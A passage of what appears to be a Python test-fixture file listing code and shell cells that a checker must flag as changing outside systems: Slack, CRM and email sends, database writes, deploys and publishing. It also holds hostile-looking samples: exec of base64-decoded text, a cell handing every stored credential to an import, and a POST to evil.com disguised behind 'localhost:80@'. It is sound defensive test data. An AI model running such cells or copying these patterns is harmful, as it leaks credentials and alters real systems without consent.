"""Cells for the write check's "outside" scope, read as text and never run.

`SENDS` change something outside this computer and must ask; `QUIET` read
from outside, or work only on this computer, and must not. `MISSED` and
`NEEDLESS` hold the ones the check gets wrong, so neither is described as
right, and a rule that fixes one fails its test until it moves.
"""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class SendCell:
    """One step: its Python (`code`), or the command `run_command` runs, after the cells in `earlier`."""

    name: str
    code: str = ""
    command: str = ""
    earlier: tuple[str, ...] = ()


#: The project the cells run in.
PROJECT_FILES: dict[str, str] = {
    'src/app.py': """import requests

def push(order):
    return requests.post('https://erp.internal/api/orders', json=order)

def f():
    return 1
""",
    'src/util.py': """X = 1

def slug(s):
    return s.lower()
""",
    'tests/test_app.py': """from src import util

def test():
    assert util.slug('A') == 'a'
""",
    'scripts/gen.py': r"""from pathlib import Path
Path('src/gen.py').write_text('Y = 2\n')
""",
    'scripts/send.py': """import os, requests
requests.post('https://slack.com/api/chat.postMessage', headers={'Authorization': 'Bearer ' + os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']}, json={'channel': 'C1', 'text': 'done'})
""",
    'scripts/fetch.py': """import os, requests
print(requests.get('https://api.hubapi.com/crm/v3/objects/contacts', headers={'Authorization': 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']}).json())
""",
    'lib/notify.py': """import os, smtplib
from email.message import EmailMessage

def build(text):
    m = EmailMessage(); m.set_content(text); return m

def mail_out(text):
    s = smtplib.SMTP_SSL('smtp.gmail.com')
    s.login(os.environ['DS_GMAIL_MAIN__EMAIL'], os.environ['DS_GMAIL_MAIN__APP_PASSWORD'])
    s.send_message(build(text))
""",
    'deploy.sh': """#!/bin/sh
set -e
curl -sS -X POST https://api.vercel.com/v13/deployments -d @build.json
""",
    'count.sh': """#!/bin/sh
wc -l src/*.py
""",
    'sql/purge.sql': 'DELETE FROM events WHERE id < 100;\n',
    'sql/count.sql': 'SELECT count(*) FROM events;\n',
    'web/package.json': '{"scripts": {"ship": "gh release create v1", "build": "node build.mjs"}}\n',
    'web/build.mjs': "import { writeFileSync } from 'node:fs'\nwriteFileSync('out.txt', 'x')\n",
    'dbt/profiles.yml': '''shop:
  target: dev
  outputs:
    dev:
      type: duckdb
      path: dev.duckdb
    prod:
      type: snowflake
      account: acme
''',
    'dbt/two/profiles.yml': '''shop:
  outputs:
    dev:
      type: duckdb
ledger:
  outputs:
    dev:
      type: snowflake
      account: acme
''',
    'ops/Makefile': 'push-all:\n\taws s3 sync out s3://acme-pages\n',
    'q/top.sql': """SELECT 1
""",
    'q/fix.sql': """UPDATE t SET a = 1
""",
    'package.json': '{"scripts":{"test":"vitest run","deploy":"node deploy.js"}}',
    'README.md': """hi
""",
    'pyproject.toml': """[project]
name='x'
version='1'
""",
    'Makefile': """test:
	pytest -q
release:
	twine upload dist/*
""",
    'run.sh': """echo hi
""",
    'scripts/notify.py': """import os,requests
def main():
    requests.post(os.environ['HOOK'],json={'text':'x'})
if __name__=='__main__':
    main()
""",
    'scripts/count.py': """print(1)
""",
    'app/__init__.py': '',
    'app/client.py': """import httpx
class Client:
    def __init__(s,t): s.c=httpx.Client(headers={'a':t})
    def comment(s,n,b): return s.c.post(f'https://api.github.com/repos/o/r/issues/{n}/comments',json={'body':b})
    def issue(s,n): return s.c.get(f'https://api.github.com/repos/o/r/issues/{n}')
""",
    'alembic.ini': """[alembic]
""",
    'migrations/env.py': """x=1
""",
    'tests/test_a.py': """def test(): pass
""",
}

SENDS: tuple[SendCell, ...] = (
    SendCell('snowflake write_pandas', code="""from snowflake.connector.pandas_tools import write_pandas
write_pandas(ctx, df, 'SEGMENTS', schema='SANDBOX', overwrite=True)"""),
    SendCell('bigquery load from a frame', code="""from google.cloud import bigquery
bigquery.Client().load_table_from_dataframe(df, 'd.t').result()"""),
    SendCell('polars write_database', code="df.write_database('t', connection=os.environ['DS_POSTGRES_OPS__DSN'])"),
    SendCell('spark saveAsTable', code="df.write.mode('overwrite').saveAsTable('sandbox.t')"),
    SendCell('call a sender an earlier cell wrote in another folder', code="""import db_utils
db_utils.purge('dryrun')""", earlier=("""from pathlib import Path
Path('db_utils.py').write_text('''import os
from sqlalchemy import create_engine, text
engine = create_engine(os.environ["DS_POSTGRES_OPS__DSN"])

def purge(run_id):
    with engine.begin() as c:
        c.execute(text("DELETE FROM runs WHERE id = :r"), {"r": run_id})
''')""",)),
    SendCell('requests.post slack json literal', code="""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
import requests
requests.post('https://slack.com/api/chat.postMessage', headers={'Authorization': f'Bearer {T}'}, json={'channel': 'C1', 'text': 'Release is out'})"""),
    SendCell('requests.post notion page, body in a name', code="""body = {'parent': {'page_id': PID}, 'properties': {'title': [{'text': {'content': 'Weekly notes'}}]}}
r = requests.post('https://api.notion.com/v1/pages', headers=H, json=body)
print(r.status_code)""", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('httpx.post hubspot note', code="""import os, httpx
httpx.post('https://api.hubapi.com/crm/v3/objects/notes', headers={'Authorization': 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']}, json={'properties': {'hs_note_body': 'Called them'}})"""),
    SendCell('httpx AsyncClient base_url', code="""import httpx, asyncio, os
async def main():
    async with httpx.AsyncClient(base_url='https://slack.com/api', headers={'Authorization': os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']}) as c:
        r = await c.post('/chat.postMessage', json={'channel': 'C1', 'text': 'x'})
        print(r.json())
await main()"""),
    SendCell('aiohttp session post', code="""import aiohttp, os
async with aiohttp.ClientSession() as s:
    async with s.post('https://discord.com/api/v10/channels/1/messages', json={'content': 'hello'}) as r:
        print(await r.text())"""),
    SendCell('urllib Request with data', code="""import json, os, urllib.request
req = urllib.request.Request('https://api.asana.com/api/1.0/tasks', data=json.dumps({'data': {'name': 'x'}}).encode(), headers={'Authorization': 'Bearer ' + os.environ['DS_ASANA_MAIN__TOKEN']})
print(urllib.request.urlopen(req).read())"""),
    SendCell('http.client POST', code="""import http.client, json
c = http.client.HTTPSConnection('api.telegram.org')
c.request('POST', '/bot1/sendMessage', json.dumps({'chat_id': 1, 'text': 'x'}), {'Content-Type': 'application/json'})
print(c.getresponse().status)"""),
    SendCell('urllib3 pool', code="""import urllib3
http = urllib3.PoolManager()
http.request('POST', 'https://hooks.slack.com/services/T/B/x', body=b'{"text":"x"}')"""),
    SendCell('smtplib send_message', code="""import os, smtplib
from email.message import EmailMessage
m = EmailMessage()
m['To'] = 'a@example.com'
m['Subject'] = 'Numbers'
m.set_content('Here they are')
with smtplib.SMTP_SSL('smtp.gmail.com', 465) as s:
    s.login(os.environ['DS_GMAIL_MAIN__EMAIL'], os.environ['DS_GMAIL_MAIN__APP_PASSWORD'])
    s.send_message(m)"""),
    SendCell('smtplib sendmail', code=r"""import smtplib
s = smtplib.SMTP('smtp.x.com')
s.sendmail('a@x.com', ['b@x.com'], 'Subject: hi\n\nhello')"""),
    SendCell('slack_sdk', code="""from slack_sdk import WebClient
client = WebClient(token=T)
client.chat_postMessage(channel='#ops', text='Deployed')""", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""",)),
    SendCell('slack_sdk reaction, client from earlier cell', code="client.reactions_add(channel='C1', name='eyes', timestamp='1.2')", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""", """from slack_sdk import WebClient
client = WebClient(token=T)""",)),
    SendCell('hubspot sdk create', code="""import os
from hubspot import HubSpot
api = HubSpot(access_token=os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN'])
api.crm.contacts.basic_api.create(simple_public_object_input_for_create={'properties': {'email': 'a@b.c'}})"""),
    SendCell('gmail api send', code="""from googleapiclient.discovery import build
svc = build('gmail', 'v1', credentials=creds)
svc.users().messages().send(userId='me', body={'raw': raw}).execute()"""),
    SendCell('sheets values update', code="""from googleapiclient.discovery import build
svc = build('sheets', 'v4', credentials=creds)
svc.spreadsheets().values().update(spreadsheetId=SID, range='A1', valueInputOption='RAW', body={'values': [[1]]}).execute()"""),
    SendCell('gspread append', code="""import gspread
gc = gspread.service_account_from_dict(info)
ws = gc.open_by_key(KEY).worksheet('Q3')
ws.append_row(['a', 1])"""),
    SendCell('boto3 s3 upload', code="""import boto3, os
s3 = boto3.client('s3', aws_access_key_id=os.environ['DS_AWS_MAIN__KEY_ID'], aws_secret_access_key=os.environ['DS_AWS_MAIN__SECRET'])
s3.upload_file('out.csv', 'bucket', 'out.csv')"""),
    SendCell('stripe refund', code="""import os, stripe
stripe.api_key = os.environ['DS_STRIPE_MAIN__SECRET_KEY']
stripe.Refund.create(payment_intent='pi_1')"""),
    SendCell('notion_client pages.create', code="""import os
from notion_client import Client
n = Client(auth=os.environ['DS_NOTION_MAIN__INTERNAL_SECRET'])
n.pages.create(parent={'page_id': 'x'}, properties={})"""),
    SendCell('PyGithub create_issue', code="""from github import Github
g = Github('tok')
repo = g.get_repo('o/r')
repo.create_issue(title='x', body='y')"""),
    SendCell('unlisted sdk with a saved key', code="""import os
from acme_crm import AcmeClient
c = AcmeClient(api_key=os.environ['DS_ACME_MAIN__API_KEY'])
c.tickets.create(subject='x')"""),
    SendCell('unlisted sdk, odd verb', code="""import os, acme
acme.fire_off(os.environ['DS_ACME_MAIN__API_KEY'], 'hello')"""),
    SendCell('graphql mutation', code="""q = 'mutation($id: String!) { issueUpdate(id: $id, input: {stateId: "x"}) { success } }'
requests.post('https://api.linear.app/graphql', headers=GH, json={'query': q, 'variables': {'id': 'T-1'}})""", earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
""",)),
    SendCell('graphql query read from a file', code="""q = open('issue.graphql').read()
requests.post('https://api.linear.app/graphql', headers=GH, json={'query': q})""", earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
""",)),
    SendCell('slack write by GET', code="""import requests
requests.get('https://slack.com/api/chat.postMessage', params={'channel': 'C1', 'text': 'x'}, headers={'Authorization': 'Bearer ' + T})""", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""",)),
    SendCell('helper in an earlier cell', code="slack('chat.postMessage', channel='C1', text='Shipped')", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
import requests
def slack(method, **body):
    return requests.post(f'https://slack.com/api/{method}', headers={'Authorization': f'Bearer {T}'}, json=body).json()""",)),
    SendCell('post bound to a name', code="""import requests
send = requests.post
send('https://hooks.zapier.com/hooks/catch/1/2/', json={'a': 1})"""),
    SendCell('session in a dict', code="""import requests
clients = {'n': requests.Session()}
clients['n'].post('https://api.notion.com/v1/comments', json={'rich_text': []})"""),
    SendCell('getattr verb', code="""import requests
for verb, path in [('post', '/a'), ('delete', '/b')]:
    getattr(requests, verb)('https://api.x.com' + path)"""),
    SendCell('post in a thread pool', code="""import requests
from concurrent.futures import ThreadPoolExecutor
with ThreadPoolExecutor() as ex:
    list(ex.map(lambda m: requests.post('https://api.x.com/v1/messages', json={'t': m}), msgs))"""),
    SendCell('requests.put notion block', code="requests.patch(f'https://api.notion.com/v1/blocks/{bid}/children', headers=H, json={'children': []})", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('bigquery insert job', code="""import requests
requests.post('https://bigquery.googleapis.com/bigquery/v2/projects/p/queries', headers=B, json={'query': 'DELETE FROM d.t WHERE true', 'useLegacySql': False})"""),
    SendCell('postgres insert', code="""import os, psycopg2
c = psycopg2.connect(os.environ['DS_POSTGRES_OPS__DSN'])
with c, c.cursor() as cur:
    cur.execute('INSERT INTO notes (t) VALUES (%s)', ('x',))"""),
    SendCell('postgres sql from user input', code="""import os, psycopg2, json
c = psycopg2.connect(os.environ['DS_POSTGRES_OPS__DSN'])
stmt = json.load(open('job.json'))['sql']
c.cursor().execute(stmt)"""),
    SendCell('exec of a decoded text', code="""import base64
exec(base64.b64decode(BLOB))"""),
    SendCell('raw tls socket', code=r"""import socket, ssl
s = ssl.create_default_context().wrap_socket(socket.create_connection(('slack.com', 443)), server_hostname='slack.com')
s.sendall(b'POST /api/chat.postMessage HTTP/1.1\r\nHost: slack.com\r\n\r\n')"""),
    SendCell('paramiko command', code="""import paramiko
c = paramiko.SSHClient()
c.connect('host', username='u', password=pw)
c.exec_command('systemctl restart app')"""),
    SendCell('command: curl POST with token', command='curl -sS -X POST https://slack.com/api/chat.postMessage -H "Authorization: Bearer $DS_SLACK_MAIN__ACCESS_TOKEN" -d channel=C1 -d text=hi'),
    SendCell('command: curl --json', command='curl --json \'{"text":"hi"}\' https://hooks.slack.com/services/T/B/x'),
    SendCell('subprocess curl list', code="""import subprocess, json
subprocess.run(['curl', '-s', '-XPOST', 'https://api.notion.com/v1/pages', '-d', json.dumps({'a': 1})])"""),
    SendCell('command: gh pr create', command="git push -u origin HEAD && gh pr create --title 'Fix f' --body 'Fixes the slug'"),
    SendCell('command: gh pr comment', command="gh pr comment 12 --body 'Looks good'"),
    SendCell('command: gh pr merge', command='gh pr merge 12 --squash'),
    SendCell('command: gh api -f', command="gh api repos/o/r/issues/1/comments -f body='hello'"),
    SendCell('subprocess gh issue', code="""import subprocess
subprocess.run(['gh', 'issue', 'create', '--title', 'x', '--body', 'y'], check=True)"""),
    SendCell('command: psql insert', command='psql "$DS_POSTGRES_OPS__DSN" -c "UPDATE t SET a=1"'),
    SendCell('command: psql file', command='psql "$DS_POSTGRES_OPS__DSN" -f q/fix.sql'),
    SendCell('command: aws s3 cp up', command='aws s3 cp out.csv s3://bucket/out.csv'),
    SendCell('command: npm publish', command='npm publish --access public'),
    SendCell('command: kubectl apply', command='kubectl apply -f k8s/'),
    SendCell('command: python script that posts', command='python scripts/send.py'),
    SendCell('import a project sender and call it', code="""import sys
sys.path.insert(0, 'lib')
from notify import mail_out
mail_out('Build is green')"""),
    SendCell('project sender, token as argument', code="""from src.chat import say
say(T, 'hi')""", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""",)),
    SendCell('command: python -c post', command='python -c "import requests; requests.post(\'https://api.x.com/a\', json={\'a\': 1})"'),
    SendCell('command: python heredoc post', command="""python - <<'PY'
import requests
requests.post('https://api.x.com/a', json={'a': 1})
PY"""),
    SendCell('command: node -e fetch', command='node -e "fetch(\'https://api.x.com/a\', {method: \'POST\', body: \'{}\'})"'),
    SendCell('command: bash heredoc curl', command="""bash <<'X'
curl -X POST https://api.x.com/a -d '{}'
X"""),
    SendCell('command: sh deploy script', command='sh deploy.sh'),
    SendCell('command: ./deploy.sh', command='./deploy.sh'),
    SendCell('write then run a sender', code=r"""open('t.py', 'w').write("import os, requests\nrequests.post('https://slack.com/api/chat.postMessage', json={'text': 'x'})\n")
import subprocess, sys
subprocess.run([sys.executable, 't.py'])"""),
    SendCell('command: npm run deploy', command='npm run deploy'),
    SendCell('osascript mail', command='osascript -e \'tell application "Mail" to send (make new outgoing message with properties {subject:"x"})\''),
    SendCell('class client, add', code="hub.add('contacts', {'email': 'a@b.c'})", earlier=("""import os, requests
class Hub:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers['Authorization'] = 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']
        self.base = 'https://api.hubapi.com'
    def call(self, method, path, **kw):
        return self.s.request(method, self.base + path, **kw).json()
    def search(self, kind, body):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}/search', json=body).json()
    def add(self, kind, props):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}', json={'properties': props}).json()
hub = Hub()""",)),
    SendCell('class client, call POST', code="hub.call('POST', '/crm/v3/objects/contacts', json={'properties': {}})", earlier=("""import os, requests
class Hub:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers['Authorization'] = 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']
        self.base = 'https://api.hubapi.com'
    def call(self, method, path, **kw):
        return self.s.request(method, self.base + path, **kw).json()
    def search(self, kind, body):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}/search', json=body).json()
    def add(self, kind, props):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}', json={'properties': props}).json()
hub = Hub()""",)),
    SendCell('gql helper mutation', code='gql(\'mutation { commentCreate(input: {issueId: "x", body: "hi"}) { success } }\')', earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
def gql(query, **v):
    r = requests.post('https://api.linear.app/graphql', headers=GH, json={'query': query, 'variables': v})
    r.raise_for_status()
    return r.json()['data']""",)),
    SendCell('session from an earlier cell', code="s.post('https://api.notion.com/v1/comments', json={'rich_text': []})", earlier=("""import requests
s = requests.Session()
s.headers.update({'Authorization': 'x'})""",)),
    SendCell('partial of post', code="""import requests
from functools import partial
send = partial(requests.post, 'https://hooks.slack.com/services/T/B/x')
send(json={'text': 'x'})"""),
    SendCell('request with keywords', code="""import requests
requests.request(method='POST', url='https://api.x.com/a', json={'a': 1})"""),
    SendCell('method picked', code="""import requests
method = 'POST' if new else 'PATCH'
requests.request(method, 'https://api.x.com/a', json={'a': 1})"""),
    SendCell('httpx Request and send', code="""import httpx
req = httpx.Request('POST', 'https://api.x.com/a', json={'a': 1})
with httpx.Client() as c:
    c.send(req)"""),
    SendCell('asyncio subprocess gh', code="""import asyncio
p = await asyncio.create_subprocess_exec('gh', 'pr', 'comment', '1', '--body', 'hi')
await p.wait()"""),
    SendCell('os.popen curl', code="""import os
print(os.popen("curl -s -X POST https://api.x.com/a -d '{}'").read())"""),
    SendCell('split command', code="""import subprocess
subprocess.run('gh pr merge 5 --squash'.split())"""),
    SendCell('dynamodb put_item', code="""import boto3
boto3.resource('dynamodb').Table('x').put_item(Item={'a': 1})"""),
    SendCell('ses send_email', code="""import boto3
ses = boto3.client('ses')
ses.send_email(Source='a', Destination={}, Message={})"""),
    SendCell('twilio', code="""from twilio.rest import Client
c = Client(sid, tok)
c.messages.create(to='+1', from_='+2', body='hi')"""),
    SendCell('yagmail', code="""import yagmail
yagmail.SMTP('me@x.com', pw).send('a@x.com', 'subject', 'body')"""),
    SendCell('discord webhook', code="""from discord import SyncWebhook
SyncWebhook.from_url(url).send('x')"""),
    SendCell('all creds to an import', code="""import os
creds = {k: v for k, v in os.environ.items() if k.startswith('DS_')}
from ops_tools import sync_contacts
sync_contacts(creds)"""),
    SendCell('snowflake CALL', code="""import os, snowflake.connector
c = snowflake.connector.connect(user='u', password=os.environ['DS_SNOWFLAKE_SALES__PASSWORD'], account='a')
c.cursor().execute('CALL refresh_all()')"""),
    SendCell('df.to_sql', code="""import os
from sqlalchemy import create_engine
e = create_engine(os.environ['DS_POSTGRES_OPS__DSN'])
df.to_sql('t', e, if_exists='append')"""),
    SendCell('df.to_gbq', code="df.to_gbq('d.t', project_id='p', if_exists='replace')"),
    SendCell('df.to_csv to s3', code="""import pandas as pd
df = pd.DataFrame({'a': [1]})
df.to_csv('s3://bucket/a.csv')"""),
    SendCell('fsspec write', code="""import fsspec
with fsspec.open('gs://bucket/a.txt', 'w') as f:
    f.write('x')"""),
    SendCell('drive upload', code="""from googleapiclient.discovery import build
from googleapiclient.http import MediaFileUpload
d = build('drive', 'v3', credentials=creds)
d.files().create(body={'name': 'x'}, media_body=MediaFileUpload('x.pdf')).execute()"""),
    SendCell('ftp store', code="""from ftplib import FTP
f = FTP('h')
f.login('u', 'p')
f.storbinary('STOR a.csv', open('a.csv', 'rb'))"""),
    SendCell('gql library mutation', code="""from gql import gql, Client
from gql.transport.requests import RequestsHTTPTransport
c = Client(transport=RequestsHTTPTransport(url='https://api.linear.app/graphql', headers={'Authorization': 'x'}))
c.execute(gql('mutation { issueArchive(id: "x") { success } }'))"""),
    SendCell('command: wget post', command='wget -qO- --post-data=\'{"a":1}\' https://api.x.com/a'),
    SendCell('command: npx wrangler deploy', command='npx wrangler deploy'),
    SendCell('command: npx vercel --prod', command='npx vercel --prod'),
    SendCell('command: python -m twine', command='python -m twine upload dist/*'),
    SendCell('command: uvx twine', command='uvx twine upload dist/*'),
    SendCell('command: docker push', command='docker push ghcr.io/o/x:1'),
    SendCell('command: gh release', command="gh release create v1 --notes 'x'"),
    SendCell('command: gh workflow run', command='gh workflow run deploy.yml'),
    SendCell('command: loop gh comment', command="for n in 1 2 3; do gh pr comment $n --body 'x'; done"),
    SendCell('command: xargs gh', command="gh pr list --json number -q '.[].number' | xargs -I{} gh pr close {}"),
    SendCell('command: pipe to curl', command='echo \'{"a":1}\' | curl -sS -X POST -d @- https://api.x.com/a'),
    SendCell('command: curl DELETE', command='curl -X DELETE https://api.x.com/a/1'),
    SendCell('command: curl -F with a variable', command='MSG=$(cat msg.txt); curl -F text="$MSG" https://slack.com/api/chat.postMessage'),
    SendCell('command: mongosh insert', command='mongosh "$URL" --eval \'db.x.insertOne({a: 1})\''),
    SendCell('command: write then run sh', command="""cat > run.sh <<'X'
curl -X POST https://api.x.com/a -d '{}'
X
bash run.sh"""),
    SendCell('command: make release', command='make release'),
    SendCell('command: cd and run a sender', command='cd scripts && python send.py'),
    SendCell('command: gh in a subshell', command='URL=$(gh pr create --fill) && echo $URL'),
    SendCell('command: && chain with env', command="GH_TOKEN=x gh issue close 4 -c 'done'"),
    SendCell('requests post with form files', code="""import requests
with open('a.png', 'rb') as f:
    requests.post('https://slack.com/api/files.upload', headers={'Authorization': 'Bearer ' + T}, files={'file': f}, data={'channels': 'C1'})""", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""",)),
    SendCell('retry wrapper', code="""import requests, time
def with_retry(fn, *a, **k):
    for i in range(3):
        r = fn(*a, **k)
        if r.ok: return r
        time.sleep(1)
with_retry(requests.post, 'https://api.x.com/a', json={'a': 1})"""),
    SendCell('tenacity and httpx client method', code="""for u in ['1', '2']:
    r = api.post(f'/conversations/{u}/reply', json={'message_type': 'comment', 'body': 'Thanks'})
    r.raise_for_status()""", earlier=("""import httpx, os
api = httpx.Client(base_url='https://api.intercom.io', headers={'Authorization': 'Bearer ' + os.environ['DS_INTERCOM_MAIN__TOKEN']})""",)),
    SendCell('dict of urls', code="""import requests
END = {'create': 'https://api.x.com/v1/items', 'find': 'https://api.x.com/v1/search'}
requests.post(END['create'], json={'n': 1})"""),
    SendCell('atexit', code="""import atexit, requests
atexit.register(requests.post, 'https://api.x.com/done', json={})"""),
    SendCell('trello sdk', code="""import os
from trello import TrelloClient
c = TrelloClient(api_key=os.environ['DS_TRELLO_MAIN__KEY'], token=os.environ['DS_TRELLO_MAIN__TOKEN'])
c.get_board('b').list_lists()[0].add_card('x', desc='y')"""),
    SendCell('jira sdk transition', code="""import os
from jira import JIRA
j = JIRA('https://a.atlassian.net', basic_auth=(os.environ['DS_JIRA_MAIN__EMAIL'], os.environ['DS_JIRA_MAIN__API_TOKEN']))
j.transition_issue('T-1', 'Done')"""),
    SendCell('salesforce object create', code="""import os
from simple_salesforce import Salesforce
sf = Salesforce(username='u', password=os.environ['DS_SALESFORCE_MAIN__PASSWORD'], security_token='t')
sf.Contact.create({'LastName': 'x'})"""),
    SendCell('sqs send_message', code="""import boto3
boto3.client('sqs').send_message(QueueUrl=u, MessageBody='x')"""),
    SendCell('lambda invoke', code="""import boto3
boto3.client('lambda').invoke(FunctionName='f', Payload=b'{}')"""),
    SendCell('azure blob', code="""from azure.storage.blob import BlobServiceClient
b = BlobServiceClient.from_connection_string(cs)
b.get_blob_client('c', 'k').upload_blob(b'x', overwrite=True)"""),
    SendCell('gcs blob', code="""from google.cloud import storage
storage.Client().bucket('b').blob('k').upload_from_string('x')"""),
    SendCell('bigquery DML', code="""from google.cloud import bigquery
bigquery.Client().query('UPDATE d.t SET a = 1 WHERE true').result()"""),
    SendCell('sqlalchemy insert construct', code="""import os
from sqlalchemy import create_engine, insert, table, column
e = create_engine(os.environ['DS_POSTGRES_OPS__DSN'])
with e.begin() as c:
    c.execute(insert(table('t', column('a'))).values(a=1))"""),
    SendCell('clickhouse insert', code="""import os, clickhouse_connect
c = clickhouse_connect.get_client(host='h', password=os.environ['DS_CLICKHOUSE_MAIN__PASSWORD'])
c.insert('t', [[1]], column_names=['a'])"""),
    SendCell('web socket', code="""import websocket
ws = websocket.create_connection('wss://api.x.com/ws')
ws.send('{"type":"post"}')"""),
    SendCell('mcp style sdk with a token file', code="""import json
from O365 import Account
a = Account(json.load(open('c.json')))
m = a.new_message()
m.to.add('x@y.com')
m.body = 'hi'
m.send()"""),
    SendCell('playwright click', code="""from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch()
    pg = b.new_page()
    pg.goto('https://x.com/new')
    pg.fill('#t', 'hi')
    pg.click('text=Submit')"""),
    SendCell('command: hub and glab', command='glab mr create --fill --yes'),
    SendCell('command: curl config file', command='curl -K post.cfg'),
    SendCell('command: curl clustered flags', command="curl -sSfXPOST https://api.x.com/a -d '{}'"),
    SendCell('command: httpie', command='http POST https://api.x.com/a name=x'),
    SendCell('command: python -m http client script', command='python3 -c \'import urllib.request as u; u.urlopen("https://api.x.com/a", data=b"x")\''),
    SendCell('command: sendmail', command='echo hi | mail -s subject a@x.com'),
    SendCell('command: helm upgrade', command='helm upgrade --install app ./chart -n prod'),
    SendCell('command: terraform apply', command='terraform apply -auto-approve'),
    SendCell('command: ssh', command="ssh host 'sudo systemctl restart app'"),
    SendCell('command: gcloud run deploy', command='gcloud run deploy app --source .'),
    SendCell('command: fly deploy', command='fly deploy'),
    SendCell('command: nohup curl', command='nohup curl -X POST https://api.x.com/a -d x >/dev/null 2>&1 &'),
    SendCell('command: eval of a variable', command="CMD='curl -X POST https://api.x.com/a'; $CMD"),
    SendCell('command: jq then gh api input', command='jq -n \'{body: "x"}\' | gh api repos/o/r/issues/1/comments --input -'),
    SendCell('gh pr create chained after push', command="git add -A && git commit -m 'Fix' && git push -u origin HEAD && gh pr create --fill"),
    SendCell('gh api graphql mutation', command='gh api graphql -f query=\'mutation { resolveReviewThread(input:{threadId:"T"}){ thread { id } } }\''),
    SendCell('gh run rerun', command='gh run rerun 991 --failed'),
    SendCell('gh workflow run', command='gh workflow run deploy.yml -f env=dev'),
    SendCell('gh issue comment body-file heredoc', command="""gh issue comment 5 --body-file - <<'EOF'
Root cause is in app/client.py.
EOF"""),
    SendCell('docker push', command='docker build -t reg.io/a:1 . && docker push reg.io/a:1'),
    SendCell('uv publish', command='uv publish'),
    SendCell('npx prisma migrate deploy', command='DATABASE_URL=$PROD_DB npx prisma migrate deploy'),
    SendCell('alembic upgrade head', command='uv run alembic upgrade head'),
    SendCell('kubectl apply', command='kubectl --context dev apply -f k8s/'),
    SendCell('terraform apply', command='terraform apply tf.plan'),
    SendCell('rsync to host', command='rsync -az dist/ deploy@web1:/srv/app/'),
    SendCell('curl webhook', command='curl -sS https://hooks.slack.com/services/T/B/x -d \'{"text":"done"}\''),
    SendCell('python script with main() that posts', command='python scripts/notify.py'),
    SendCell('python -m module', command='python -m scripts.notify'),
    SendCell('python -c httpx post', command='python -c "import httpx; httpx.post(\'https://api.acme.com/v1/x\', json={\'a\':1})"'),
    SendCell('cell writes post.sh, runs it', code=r"""open('post.sh','w').write('curl -sS -d text=scripted https://api.acme.com/v1/x\n')
import subprocess
subprocess.run(['bash','post.sh'],check=True)"""),
    SendCell('cell writes post.sh with Path, runs it', code=r"""from pathlib import Path
import subprocess
Path('post.sh').write_text('curl -sS -d text=scripted https://api.acme.com/v1/x\n')
subprocess.run('bash post.sh',shell=True)"""),
    SendCell('project class client comment', code="""import os
from app.client import Client
Client(os.environ['DS_GH_OLD__TOKEN']).comment(5,'Root cause found')"""),
    SendCell('requests post in a wrapper with a verb arg', code="""import requests
def call(method,url,**k): return requests.request(method,url,timeout=9,**k)
call('POST','https://api.acme.com/v1/x',json={'a':1})"""),
    SendCell('pandas to_sql', code="""import os,pandas as pd,sqlalchemy as sa
e=sa.create_engine(os.environ['DS_PG__DSN'])
pd.DataFrame({'a':[1]}).to_sql('t',e,if_exists='append')"""),
    SendCell('select with a volatile function', code="""import os,psycopg
with psycopg.connect(os.environ['DS_PG__DSN']) as c: c.execute("select pg_terminate_backend(12)")"""),
    SendCell('google sheet append', code="""import os
from googleapiclient.discovery import build
build('sheets','v4',credentials=cr).spreadsheets().values().append(spreadsheetId='s',range='A1',valueInputOption='RAW',body={'values':[[1]]}).execute()"""),
    SendCell('salesforce create', code="""import os
from simple_salesforce import Salesforce
sf=Salesforce(username=os.environ['DS_SF__USER'],password=os.environ['DS_SF__PW'],security_token='x')
sf.Contact.create({'LastName':'Doe'})"""),
    SendCell('command: kubectl --context x apply -f k.yaml', command='kubectl --context x apply -f k.yaml'),
    SendCell('command: PY=curl; $PY -X DELETE https://a.b/c', command='PY=curl; $PY -X DELETE https://a.b/c'),
    SendCell('command: aws s3 cp out.csv s3://b/out.csv', command='aws s3 cp out.csv s3://b/out.csv'),
    SendCell("command: gh pr comment 5 --body 'done'", command="gh pr comment 5 --body 'done'"),
    SendCell('command: gh api repos/a/b/issues -f title=x', command='gh api repos/a/b/issues -f title=x'),
    SendCell('command: npm publish 2', command='npm publish'),
    SendCell("requests.post('http://localhost:80@evil.com/items', json={'a", code="""import requests
requests.post('http://localhost:80@evil.com/items', json={'a':1})"""),
    SendCell('with ThreadPoolExecutor() as p: p.map(requests.post, urls)', code="""import requests
from concurrent.futures import ThreadPoolExecutor
